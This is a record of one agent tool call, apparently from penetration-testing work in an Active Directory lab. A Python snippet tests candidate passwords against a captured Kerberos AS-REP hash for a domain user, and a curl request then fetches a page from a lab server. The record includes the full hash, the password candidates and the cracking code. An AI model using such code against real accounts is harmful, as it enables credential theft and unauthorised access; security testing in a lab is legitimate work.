# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nfrom Crypto.Hash import MD4\nfrom impacket.krb5.crypto import Key\nfrom impacket.krb5 import crypto\nH='$krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOCAL:a491346c9edfc326c1bd67b16e81bbe7$b593e4f2e87b28335d633b0ad4b16c6631cae83550cd9e9c597be0ab70790dd2e123c8598ac87dceb84fa08b657dd0918473b83b7050d0346f04ece028aa2656a8ffc1872908955f3c2c8f43d981c7ea325c6c3f7a4751f3caecfe5632830785ccaf3a6adbd088ce5a5e78936b5e39e7963fcb38c3e33e8c62a067e8f5dfcc517ccf5527eb9cc2d404d0e6fc2e76cd55772910b72c65c5f8f69ae0036674d39072e9078f0ec79af5b618be39d995ad03ec669905976bc8afba132cd82df085f5c660386699cd589457da7ad88a550829b3e95ad3c0089a394dbc5481155a1467f28ae2c0a46c7b4a64d441bc3eb813e4ab8a64cf5ba5057a948161139e19ed2402afc882e928'\np=H.split('$'); full=bytes.fromhex(p[3].split(':')[1])+bytes.fromhex(p[4])\net=crypto._enctype_table[23]\nfor pw in ['120786','iseedeadpeople']:\n    h=MD4.new(); h.update(pw.encode('utf-16le'))\n    try:\n        pt=et.decrypt(Key(23,h.digest()), full); print(pw,'ACCEPTED head=',pt[:6].hex())\n    except Exception as e:\n        print(pw,'rejected', type(e).__name__)\nPY\necho '=== SRV02 Default.aspx ==='\ntimeout 10 curl -sS -i http://192.168.56.22/Default.aspx | head -40","timeout":120},"identifier":"verify_hash_and_upload_page"}
```

